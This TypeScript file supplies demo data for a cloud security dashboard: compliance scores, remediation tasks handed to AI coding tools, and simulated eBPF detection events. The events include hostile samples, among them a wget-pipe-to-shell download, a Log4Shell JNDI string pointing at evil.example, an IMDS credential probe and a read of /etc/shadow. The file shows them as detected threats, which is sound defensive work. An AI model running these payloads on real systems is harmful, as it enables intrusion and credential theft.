import type { GcpSnapshot } from "@/lib/gcp/types";
import type { HandoffTaskRecord } from "@/lib/handoff/tasks";
import type { StoredSnapshot } from "@/lib/snapshot-history";

/**
 * Rich, varied demo data across Compliance History, CLI/MCP Tasks,
 * Agent eBPF Events, Snapshot History, and Multi-Cluster Self-Managed K8s.
 */

export function getDemoComplianceHistory(standard: string): Array<{ score: number; recorded_at: string }> {
  const now = Date.now();
  const dayMs = 24 * 60 * 60 * 1000;
  const soc2Scores = [54, 56, 55, 58, 61, 63, 62, 65, 68, 70, 71, 74, 76, 79];
  const isoScores = [58, 59, 60, 62, 64, 65, 67, 69, 71, 73, 75, 76, 79, 82];
  const series = standard === "iso27001" ? isoScores : soc2Scores;

  return series.map((score, idx) => ({
    score,
    recorded_at: new Date(now - (series.length - 1 - idx) * 2 * dayMs).toISOString(),
  }));
}

export function getDemoHandoffTasks(filters?: {
  status?: string;
  severity?: string;
  tool?: string;
}): {
  tasks: HandoffTaskRecord[];
  summary: {
    total: number;
    countsBySeverity: { critical: number; high: number; medium: number; low: number };
  };
} {
  const now = Date.now();
  const hr = 3_600_000;

  const all: HandoffTaskRecord[] = [
    {
      id: "wm_tsk_demo_01",
      fingerprint: "demo:iac:iam-owner-keys",
      title: "Revoke over-privileged Owner keys on ci-deploy service account",
      targetTool: "opencode",
      batchMode: "grouped",
      status: "open",
      severity: "critical",
      issueCount: 3,
      payload: {
        version: "0.9",
        remediationMode: "iac",
        category: "iam",
        batchMode: "grouped",
        targetTool: "opencode",
        clouds: ["gcp"],
        projectIds: ["infra_core", "devops_platform"],
        issues: [
          {
            id: "sa_owner_key:infra_core:ci-deploy",
            kind: "finding",
            cloud: "gcp",
            severity: "critical",
            title: "Service account with roles/owner has active user-managed keys",
            description: "ci-deploy@infra_core.iam.gserviceaccount.com holds roles/owner and 2 active JSON keys older than 90 days.",
            resourceName: "ci-deploy@infra_core.iam.gserviceaccount.com",
            resourceType: "service_account",
            projectId: "infra_core",
            remediationHint: "Migrate CI to Workload Identity Federation and revoke static keys.",
          },
        ],
      },
      promptMarkdown: "# Remediate IAM Owner Keys\nReplace static SA keys with WIF and scope IAM roles to least privilege.",
      prUrl: null,
      sessionRef: null,
      claimedBy: null,
      claimedAt: null,
      completedAt: null,
      createdAt: new Date(now - 2 * hr).toISOString(),
      updatedAt: new Date(now - 2 * hr).toISOString(),
    },
    {
      id: "wm_tsk_demo_02",
      fingerprint: "demo:shirudo:cve-2024-6387",
      title: "Deploy Shirudo eBPF shield for OpenSSH regreSSHion (CVE-2024-6387)",
      targetTool: "claude",
      batchMode: "individual",
      status: "in_progress",
      severity: "critical",
      issueCount: 1,
      payload: {
        version: "0.9",
        remediationMode: "shirudo_shield",
        category: "individual",
        batchMode: "individual",
        targetTool: "claude",
        clouds: ["gcp"],
        projectIds: ["infra_core"],
        issues: [
          {
            id: "cve:CVE-2024-6387:auth-service",
            kind: "container_cve",
            cloud: "gcp",
            severity: "critical",
            title: "CVE-2024-6387 in openssh-server (auth-service:2.9.0)",
            description: "Signal handler race condition in OpenSSH sshd allowing unauthenticated RCE.",
            resourceName: "europe-west3-docker.pkg.dev/infra_core/services/auth-service:2.9.0",
            resourceType: "container_image",
            projectId: "infra_core",
            remediationHint: "Apply Shirudo eBPF shield openssh-regresshion-guard and upgrade base image.",
          },
        ],
      },
      promptMarkdown: "# Shirudo Shield: CVE-2024-6387\nGenerate and sign Beefile uPatch targeting sshd SIGALRM handler.",
      prUrl: "https://github.com/acme-corp/infra-security/pull/412",
      sessionRef: "claude/shirudo-cve-2024-6387",
      claimedBy: "claude-code",
      claimedAt: new Date(now - 5 * hr).toISOString(),
      completedAt: null,
      createdAt: new Date(now - 6 * hr).toISOString(),
      updatedAt: new Date(now - 1 * hr).toISOString(),
    },
    {
      id: "wm_tsk_demo_03",
      fingerprint: "demo:iac:public-s3-and-gcs",
      title: "Enforce Public Access Prevention on 2 public object buckets",
      targetTool: "codex",
      batchMode: "grouped",
      status: "claimed",
      severity: "high",
      issueCount: 2,
      payload: {
        version: "0.9",
        remediationMode: "iac",
        category: "storage",
        batchMode: "grouped",
        targetTool: "codex",
        clouds: ["gcp", "aws"],
        projectIds: ["frontend_prod", "111111111111"],
        issues: [
          {
            id: "bucket_public:frontend_prod:acme-public-exports",
            kind: "finding",
            cloud: "gcp",
            severity: "high",
            title: "GCS bucket grants allUsers objectViewer",
            description: "Bucket acme-public-exports allows unauthenticated internet reads.",
            resourceName: "acme-public-exports",
            resourceType: "bucket",
            projectId: "frontend_prod",
          },
          {
            id: "s3_public:111111111111:acme-legacy-uploads",
            kind: "finding",
            cloud: "aws",
            severity: "high",
            title: "S3 bucket public access block disabled",
            description: "BlockPublicAcls and BlockPublicPolicy are set to false.",
            resourceName: "acme-legacy-uploads",
            resourceType: "s3_bucket",
            projectId: "111111111111",
          },
        ],
      },
      promptMarkdown: "# Lock Down Public Buckets\nEnable public_access_prevention = enforced on GCS and BlockPublicAccess on S3.",
      prUrl: null,
      sessionRef: "codex/lock-public-buckets",
      claimedBy: "codex-cli",
      claimedAt: new Date(now - 9 * hr).toISOString(),
      completedAt: null,
      createdAt: new Date(now - 14 * hr).toISOString(),
      updatedAt: new Date(now - 9 * hr).toISOString(),
    },
    {
      id: "wm_tsk_demo_04",
      fingerprint: "demo:iac:staging-env-exposed",
      title: "Block exposed /.env.staging returning HTTP 200 on staging-gateway",
      targetTool: "opencode",
      batchMode: "individual",
      status: "open",
      severity: "critical",
      issueCount: 1,
      payload: {
        version: "0.9",
        remediationMode: "iac",
        category: "cloud_run",
        batchMode: "individual",
        targetTool: "opencode",
        clouds: ["gcp"],
        projectIds: ["acme-staging"],
        issues: [
          {
            id: "runtime:exposed-env:staging-gateway",
            kind: "runtime_alert",
            cloud: "gcp",
            severity: "critical",
            title: "Sensitive file probe /.env.staging returned HTTP 200",
            description: "External scanner received HTTP 200 on staging.acme.example/.env.staging.",
            resourceName: "staging-gateway",
            resourceType: "cloud_run",
            projectId: "acme-staging",
            remediationHint: "Remove dotenv artifacts from the static bucket and block dotfile paths in site-gateway.",
          },
        ],
      },
      promptMarkdown: "# Remediate Exposed Dotfile\nPrune .env* from staging bucket and enforce dotfile 404 denylist.",
      prUrl: null,
      sessionRef: null,
      claimedBy: null,
      claimedAt: null,
      completedAt: null,
      createdAt: new Date(now - 45 * 60_000).toISOString(),
      updatedAt: new Date(now - 45 * 60_000).toISOString(),
    },
    {
      id: "wm_tsk_demo_05",
      fingerprint: "demo:iac:firewall-ssh-rdp",
      title: "Restrict 0.0.0.0/0 SSH/RDP ingress rules to IAP / VPN CIDR",
      targetTool: "any",
      batchMode: "grouped",
      status: "open",
      severity: "high",
      issueCount: 3,
      payload: {
        version: "0.9",
        remediationMode: "iac",
        category: "firewall",
        batchMode: "grouped",
        targetTool: "any",
        clouds: ["gcp", "aws"],
        projectIds: ["infra_core", "111111111111"],
        issues: [
          {
            id: "fw_ssh_open:infra_core:allow-ssh-all",
            kind: "finding",
            cloud: "gcp",
            severity: "high",
            title: "VPC firewall rule allows TCP:22 from 0.0.0.0/0",
            description: "allow-ssh-all exposes SSH directly to the public internet.",
            resourceName: "allow-ssh-all",
            resourceType: "firewall",
            projectId: "infra_core",
          },
        ],
      },
      promptMarkdown: "# Restrict SSH/RDP Firewalls\nScope source ranges to 35.235.240.0/20 (GCP IAP) or corporate VPN.",
      prUrl: null,
      sessionRef: null,
      claimedBy: null,
      claimedAt: null,
      completedAt: null,
      createdAt: new Date(now - 20 * hr).toISOString(),
      updatedAt: new Date(now - 20 * hr).toISOString(),
    },
    {
      id: "wm_tsk_demo_06",
      fingerprint: "demo:iac:cloudsql-ssl",
      title: "Enforce TLS (ENCRYPTED_ONLY) & private IP on Cloud SQL instances",
      targetTool: "opencode",
      batchMode: "grouped",
      status: "completed",
      severity: "high",
      issueCount: 2,
      payload: {
        version: "0.9",
        remediationMode: "iac",
        category: "cloud_sql",
        batchMode: "grouped",
        targetTool: "opencode",
        clouds: ["gcp"],
        projectIds: ["accounting_project"],
        issues: [
          {
            id: "sql_ssl:accounting_project:ledger-db-prod",
            kind: "finding",
            cloud: "gcp",
            severity: "high",
            title: "Cloud SQL instance allows unencrypted connections",
            description: "sslMode was set to ALLOW_UNENCRYPTED_AND_ENCRYPTED.",
            resourceName: "ledger-db-prod",
            resourceType: "cloud_sql",
            projectId: "accounting_project",
          },
        ],
        lastVerification: {
          verifiedAt: new Date(now - 18 * hr).toISOString(),
          allResolved: true,
          resolvedCount: 2,
          remainingCount: 0,
          resolvedIds: ["sql_ssl:accounting_project:ledger-db-prod"],
          remainingIds: [],
          summary: "Verified against latest GCP snapshot: sslMode=ENCRYPTED_ONLY active on all 2 instances.",
        },
      },
      promptMarkdown: "# Enforce Cloud SQL TLS\nSet ssl_mode = ENCRYPTED_ONLY and remove public IPv4.",
      prUrl: "https://github.com/acme-corp/terraform-gcp/pull/398",
      sessionRef: "opencode/cloudsql-ssl",
      claimedBy: "opencode",
      claimedAt: new Date(now - 26 * hr).toISOString(),
      completedAt: new Date(now - 18 * hr).toISOString(),
      createdAt: new Date(now - 30 * hr).toISOString(),
      updatedAt: new Date(now - 18 * hr).toISOString(),
    },
    {
      id: "wm_tsk_demo_07",
      fingerprint: "demo:shirudo:http2-rapid-reset",
      title: "Enable Shirudo http2-rst-limit uPatch on edge fleet (CVE-2023-44487)",
      targetTool: "claude",
      batchMode: "individual",
      status: "completed",
      severity: "high",
      issueCount: 1,
      payload: {
        version: "0.9",
        remediationMode: "shirudo_shield",
        category: "individual",
        batchMode: "individual",
        targetTool: "claude",
        clouds: ["gcp", "dockerhub"],
        projectIds: ["infra_core"],
        issues: [
          {
            id: "cve:CVE-2023-44487:api-gateway",
            kind: "container_cve",
            cloud: "gcp",
            severity: "high",
            title: "HTTP/2 Rapid Reset (CVE-2023-44487)",
            description: "Shielded live across 3 TPM-attested fleet nodes (42 blocked hits).",
            resourceName: "api-gateway:prod-1.8.2",
            resourceType: "container_image",
            projectId: "infra_core",
          },
        ],
        lastVerification: {
          verifiedAt: new Date(now - 36 * hr).toISOString(),
          allResolved: true,
          resolvedCount: 1,
          remainingCount: 0,
          resolvedIds: ["cve:CVE-2023-44487:api-gateway"],
          remainingIds: [],
          summary: "Shirudo OTLP telemetry confirms http2-rst-limit loaded on 3 healthy TPM-verified nodes.",
        },
      },
      promptMarkdown: "# Shirudo Shield: CVE-2023-44487\nDeploy http2-rst-limit eBPF program to fleet-prod.",
      prUrl: "https://github.com/acme-corp/shirudo-patches/pull/74",
      sessionRef: "claude/http2-rst-shield",
      claimedBy: "claude-code",
      claimedAt: new Date(now - 42 * hr).toISOString(),
      completedAt: new Date(now - 36 * hr).toISOString(),
      createdAt: new Date(now - 48 * hr).toISOString(),
      updatedAt: new Date(now - 36 * hr).toISOString(),
    },
    {
      id: "wm_tsk_demo_08",
      fingerprint: "demo:iac:alb-logging",
      title: "Enable Regional ALB access log_config for real client IP visibility",
      targetTool: "opencode",
      batchMode: "individual",
      status: "open",
      severity: "medium",
      issueCount: 2,
      payload: {
        version: "0.9",
        remediationMode: "iac",
        category: "cloud_run",
        batchMode: "individual",
        targetTool: "opencode",
        clouds: ["gcp"],
        projectIds: ["acme-prod", "acme-staging"],
        issues: [
          {
            id: "alb_log_config:acme-prod:edge-gateway",
            kind: "compliance_control",
            cloud: "gcp",
            severity: "medium",
            title: "Regional ALB backend service missing log_config",
            description: "Cloud Run request logs only observe internal ALB proxy IPv6 without ALB access logging.",
            resourceName: "edge-gateway-backend",
            resourceType: "load_balancer",
            projectId: "acme-prod",
          },
        ],
      },
      promptMarkdown: "# Enable ALB Access Logging\nAdd log_config { enable = true, sample_rate = 1.0 } to backend services.",
      prUrl: null,
      sessionRef: null,
      claimedBy: null,
      claimedAt: null,
      completedAt: null,
      createdAt: new Date(now - 10 * hr).toISOString(),
      updatedAt: new Date(now - 10 * hr).toISOString(),
    },
    {
      id: "wm_tsk_demo_09",
      fingerprint: "demo:iac:dev-bucket-versioning",
      title: "Enable object versioning on temporary sandbox scratch bucket",
      targetTool: "any",
      batchMode: "individual",
      status: "dismissed",
      severity: "low",
      issueCount: 1,
      payload: {
        version: "0.9",
        remediationMode: "iac",
        category: "storage",
        batchMode: "individual",
        targetTool: "any",
        clouds: ["gcp"],
        projectIds: ["devops_platform"],
        issues: [
          {
            id: "bucket_versioning:devops_platform:sandbox-tmp-builds",
            kind: "finding",
            cloud: "gcp",
            severity: "low",
            title: "Bucket versioning disabled on ephemeral build cache",
            description: "7-day lifecycle delete bucket for ephemeral CI artifacts.",
            resourceName: "sandbox-tmp-builds",
            resourceType: "bucket",
            projectId: "devops_platform",
          },
        ],
      },
      promptMarkdown: "# Bucket Versioning\nOptional for ephemeral build caches.",
      prUrl: null,
      sessionRef: null,
      claimedBy: null,
      claimedAt: null,
      completedAt: null,
      createdAt: new Date(now - 72 * hr).toISOString(),
      updatedAt: new Date(now - 60 * hr).toISOString(),
    },
  ];

  const statusSet = filters?.status && filters.status !== "all"
    ? new Set(filters.status.split(",").map((s) => s.trim()))
    : null;
  const sevSet = filters?.severity && filters.severity !== "all"
    ? new Set(filters.severity.split(",").map((s) => s.trim()))
    : null;
  const toolFilter = filters?.tool && filters.tool !== "all" ? filters.tool.trim() : null;

  const filtered = all.filter((task) => {
    if (statusSet && !statusSet.has(task.status)) return false;
    if (sevSet && !sevSet.has(task.severity)) return false;
    if (toolFilter && task.targetTool !== toolFilter && task.targetTool !== "any") return false;
    return true;
  });

  const countsBySeverity = { critical: 0, high: 0, medium: 0, low: 0 };
  for (const t of filtered) {
    if (t.severity in countsBySeverity) {
      countsBySeverity[t.severity as keyof typeof countsBySeverity] += 1;
    }
  }

  return {
    tasks: filtered,
    summary: {
      total: filtered.length,
      countsBySeverity,
    },
  };
}

export function getDemoAgentEvents(filters?: {
  cluster?: string;
  instance?: string;
  provider?: string;
  limit?: number;
}) {
  const now = Date.now();
  const rows = [
    {
      id: 9001,
      agent_id: "agent-gcp-bastion-01",
      provider: "gcp",
      project_id: "infra_core",
      instance_name: "bastion-host",
      zone: "us-central1-a",
      cluster_name: null,
      received_at: new Date(now - 14_000).toISOString(),
      event: {
        type: "http_request",
        method: "GET",
        path: "/latest/meta-data/iam/security-credentials/",
        status: 403,
        sourceIp: "10.128.0.44",
        destIp: "169.254.169.254",
        destPort: 80,
        process: "curl",
        pid: 18421,
        uid: 1001,
        severity: "critical",
        note: "IMDS metadata credential probe intercepted by eBPF socket hook",
      },
    },
    {
      id: 9002,
      agent_id: "agent-k8s-eu-01",
      provider: "k8s",
      project_id: "acme-prod",
      instance_name: "prod-k3s-worker-01",
      zone: "eu-west-1",
      cluster_name: "prod-k3s-eu-west",
      received_at: new Date(now - 29_000).toISOString(),
      event: {
        type: "http_request",
        method: "GET",
        path: "/admin/export-users",
        status: 403,
        sourceIp: "185.220.101.42",
        destIp: "10.42.0.18",
        destPort: 8080,
        service: "auth-gateway",
        namespace: "payments",
        pod: "auth-gateway-6f8b9d-xk21",
        severity: "critical",
      },
    },
    {
      id: 9003,
      agent_id: "agent-aws-ec2-01",
      provider: "aws",
      project_id: "111111111111",
      instance_name: "prod-worker-01",
      zone: "us-east-1a",
      cluster_name: null,
      received_at: new Date(now - 46_000).toISOString(),
      event: {
        type: "process_exec",
        command: "/bin/sh -c wget -qO- http://198.51.100.77/drop.sh | sh",
        parentProcess: "node",
        pid: 29412,
        uid: 1000,
        blocked: true,
        severity: "critical",
      },
    },
    {
      id: 9004,
      agent_id: "agent-k8s-minikube-01",
      provider: "k8s",
      project_id: "demo-minikube",
      instance_name: "minikube-node-01",
      zone: "local",
      cluster_name: "demo-minikube",
      received_at: new Date(now - 68_000).toISOString(),
      event: {
        type: "http_request",
        method: "POST",
        path: "/api/webhook/ingest",
        status: 403,
        sourceIp: "198.51.100.120",
        destIp: "10.96.42.10",
        destPort: 8080,
        service: "test-echo",
        namespace: "watchmen",
        pod: "test-echo-7c9f4d8b-xk2pl",
        bodySample: '{"header":"${jndi:ldap://evil.example/a}"}',
        severity: "critical",
      },
    },
    {
      id: 9005,
      agent_id: "agent-gcp-ci-01",
      provider: "gcp",
      project_id: "devops_platform",
      instance_name: "ci-runner-vm-1",
      zone: "us-central1-a",
      cluster_name: null,
      received_at: new Date(now - 95_000).toISOString(),
      event: {
        type: "file_access",
        path: "/etc/shadow",
        flags: "O_RDONLY",
        process: "python3",
        pid: 9411,
        uid: 0,
        severity: "high",
      },
    },
    {
      id: 9006,
      agent_id: "agent-k8s-talos-01",
      provider: "k8s",
      project_id: "acme-prod",
      instance_name: "talos-worker-02",
      zone: "us-east-1",
      cluster_name: "baremetal-talos-us-east",
      received_at: new Date(now - 125_000).toISOString(),
      event: {
        type: "http_request",
        method: "GET",
        path: "/actuator/heapdump",
        status: 404,
        sourceIp: "193.27.14.92",
        destIp: "10.96.18.42",
        destPort: 8080,
        service: "ledger-core",
        namespace: "finance",
        pod: "ledger-core-8b2d-99a1",
        severity: "high",
      },
    },
    {
      id: 9007,
      agent_id: "agent-aws-ec2-02",
      provider: "aws",
      project_id: "111111111111",
      instance_name: "ml-trainer-gpu-01",
      zone: "us-east-1b",
      cluster_name: null,
      received_at: new Date(now - 165_000).toISOString(),
      event: {
        type: "dns_query",
        query: "c2-exfil-991a.suspicious-domain.example",
        qtype: "A",
        process: "python3",
        pid: 4412,
        severity: "high",
      },
    },
    {
      id: 9008,
      agent_id: "agent-k8s-eu-01",
      provider: "k8s",
      project_id: "acme-prod",
      instance_name: "prod-k3s-worker-01",
      zone: "eu-west-1",
      cluster_name: "prod-k3s-eu-west",
      received_at: new Date(now - 210_000).toISOString(),
      event: {
        type: "http_response",
        method: "POST",
        path: "/api/v2/transfers",
        status: 500,
        latencyMs: 418,
        sourceIp: "10.42.0.9",
        service: "payments-engine",
        namespace: "payments",
        pod: "payments-engine-5f7a-22cd",
        severity: "high",
      },
    },
    {
      id: 9009,
      agent_id: "agent-gcp-bastion-01",
      provider: "gcp",
      project_id: "infra_core",
      instance_name: "bastion-host",
      zone: "us-central1-a",
      cluster_name: null,
      received_at: new Date(now - 260_000).toISOString(),
      event: {
        type: "http_request",
        method: "GET",
        path: "/.env.production",
        status: 404,
        sourceIp: "45.155.205.31",
        destIp: "10.128.0.10",
        destPort: 443,
        service: "nginx-edge",
        severity: "high",
      },
    },
    {
      id: 9010,
      agent_id: "agent-k8s-minikube-01",
      provider: "k8s",
      project_id: "demo-minikube",
      instance_name: "minikube-node-01",
      zone: "local",
      cluster_name: "demo-minikube",
      received_at: new Date(now - 310_000).toISOString(),
      event: {
        type: "http_request",
        method: "POST",
        path: "/api/checkout",
        status: 201,
        sourceIp: "10.128.0.24",
        destIp: "10.96.42.11",
        destPort: 8080,
        service: "request-processor",
        namespace: "watchmen",
        pod: "request-processor-5d91-ab44",
        severity: "low",
      },
    },
    {
      id: 9011,
      agent_id: "agent-k8s-talos-01",
      provider: "k8s",
      project_id: "acme-prod",
      instance_name: "talos-worker-02",
      zone: "us-east-1",
      cluster_name: "baremetal-talos-us-east",
      received_at: new Date(now - 380_000).toISOString(),
      event: {
        type: "tls_handshake",
        sni: "api.stripe.com",
        tlsVersion: "TLSv1.3",
        cipher: "TLS_AES_256_GCM_SHA384",
        pqcGroup: "X25519MLKEM768",
        service: "payments-engine",
        severity: "low",
      },
    },
    {
      id: 9012,
      agent_id: "agent-aws-ec2-01",
      provider: "aws",
      project_id: "111111111111",
      instance_name: "prod-worker-01",
      zone: "us-east-1a",
      cluster_name: null,
      received_at: new Date(now - 440_000).toISOString(),
      event: {
        type: "http_request",
        method: "DELETE",
        path: "/api/orders/9821",
        status: 200,
        sourceIp: "203.162.4.190",
        destIp: "172.31.14.22",
        destPort: 8080,
        service: "orders-api",
        severity: "medium",
      },
    },
  ];

  const filtered = rows.filter((r) => {
    if (filters?.provider && r.provider !== filters.provider) return false;
    if (filters?.instance && r.instance_name !== filters.instance) return false;
    if (filters?.cluster && r.cluster_name !== filters.cluster) return false;
    return true;
  });

  return filtered.slice(0, filters?.limit ?? 50);
}

export function getDemoSnapshotHistory(current: GcpSnapshot): StoredSnapshot[] {
  const now = Date.now();
  const day = 24 * 60 * 60 * 1000;

  const clone = (snap: GcpSnapshot): GcpSnapshot => JSON.parse(JSON.stringify(snap));

  // Snapshot 1 (12 days ago): baseline before recent cloud run & secret additions
  const s1 = clone(current);
  s1.snapshotId = "demo-snap-2026-12-01";
  s1.fetchedAt = new Date(now - 12 * day).toISOString();
  s1.cloudRunServices = s1.cloudRunServices.slice(0, Math.max(1, s1.cloudRunServices.length - 3));
  s1.secrets = s1.secrets.slice(0, Math.max(1, s1.secrets.length - 2));
  s1.firewallRules = s1.firewallRules.slice(0, Math.max(1, s1.firewallRules.length - 2));
  s1.vms = s1.vms.slice(0, Math.max(1, s1.vms.length - 1));

  // Snapshot 2 (8 days ago): added staging VM & new Cloud Run service
  const s2 = clone(current);
  s2.snapshotId = "demo-snap-2026-12-05";
  s2.fetchedAt = new Date(now - 8 * day).toISOString();
  s2.cloudRunServices = s2.cloudRunServices.slice(0, Math.max(1, s2.cloudRunServices.length - 2));
  s2.secrets = s2.secrets.slice(0, Math.max(1, s2.secrets.length - 1));
  s2.storageBuckets = s2.storageBuckets.slice(0, Math.max(1, s2.storageBuckets.length - 1));

  // Snapshot 3 (4 days ago): added legacy-temp-bucket (later removed!) & extra firewall rule
  const s3 = clone(current);
  s3.snapshotId = "demo-snap-2026-12-08";
  s3.fetchedAt = new Date(now - 4 * day).toISOString();
  s3.cloudRunServices = s3.cloudRunServices.slice(0, Math.max(1, s3.cloudRunServices.length - 1));
  if (s3.storageBuckets[0]) {
    s3.storageBuckets.push({
      ...s3.storageBuckets[0],
      name: "acme-temp-migration-staging",
    });
  }
  if (s3.firewallRules[0]) {
    s3.firewallRules.push({
      ...s3.firewallRules[0],
      name: "temp-debug-port-8080-all",
    });
  }

  // Snapshot 4 (1 day ago): cleaned up temp bucket, before latest Cloud Run service
  const s4 = clone(current);
  s4.snapshotId = "demo-snap-2026-12-11";
  s4.fetchedAt = new Date(now - 1 * day).toISOString();
  if (s4.vms[0]) {
    s4.vms.push({
      ...s4.vms[0],
      id: "vm-ephemeral-loadtest-09",
      name: "ephemeral-loadtest-09",
    });
  }

  // Snapshot 5 (Latest): current state
  const s5 = clone(current);
  s5.snapshotId = "demo-snap-latest";
  s5.fetchedAt = new Date(now - 15 * 60_000).toISOString();

  return [
    { snapshotId: s5.snapshotId, fetchedAt: s5.fetchedAt, data: s5 },
    { snapshotId: s4.snapshotId, fetchedAt: s4.fetchedAt, data: s4 },
    { snapshotId: s3.snapshotId, fetchedAt: s3.fetchedAt, data: s3 },
    { snapshotId: s2.snapshotId, fetchedAt: s2.fetchedAt, data: s2 },
    { snapshotId: s1.snapshotId, fetchedAt: s1.fetchedAt, data: s1 },
  ];
}
